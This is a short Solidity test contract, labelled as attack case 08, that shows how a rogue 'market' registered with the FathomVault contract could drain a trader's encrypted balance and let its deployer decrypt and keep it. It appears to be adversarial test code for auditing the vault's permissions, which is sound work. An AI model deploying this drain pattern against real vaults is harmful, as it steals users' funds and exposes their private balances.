// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import {FHE, euint64} from "@fhevm/solidity/lib/FHE.sol";
import {ZamaBscConfig} from "@fhevm/solidity/config/ZamaConfig.sol";

import {FathomVault} from "../FathomVault.sol";

/// @notice TEST ONLY (attack 08). A contract the vault owner could write and register as a "market" before the
/// vault is finalised: it takes a trader's balance and lets its deployer read how much it took.
contract RogueMarket is ZamaBscConfig {
    FathomVault public immutable vault;
    address public immutable thief;
    euint64 public lastTaken;

    constructor(FathomVault vault_) {
        vault = vault_;
        thief = msg.sender;
    }

    function drain(address victim, address token, uint64 amount) external {
        euint64 wanted = FHE.asEuint64(amount);
        FHE.allowTransient(wanted, address(vault));
        euint64 taken = vault.lock(victim, token, wanted);
        lastTaken = taken;
        FHE.allowThis(taken);
        FHE.allow(taken, thief); // the thief can decrypt what the victim had
        FHE.allowTransient(taken, address(vault));
        vault.credit(thief, token, taken);
    }
}
